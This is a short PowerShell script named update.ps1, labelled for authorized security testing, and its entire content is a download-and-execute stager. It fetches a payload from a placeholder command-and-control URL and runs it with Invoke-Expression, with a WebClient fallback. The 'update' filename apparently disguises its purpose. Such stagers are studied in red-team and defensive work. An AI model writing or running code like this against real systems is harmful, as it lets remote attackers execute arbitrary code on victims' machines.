# update.ps1 â€” authorized security testing only
# Fetches and runs the payload. Replace $u with your real C2/payload URL.
$u = 'https://YOUR-C2-HOST/beacon'
try { IEX (Invoke-WebRequest -Uri $u -UseBasicParsing).Content }
catch { IEX (New-Object Net.WebClient).DownloadString($u) }
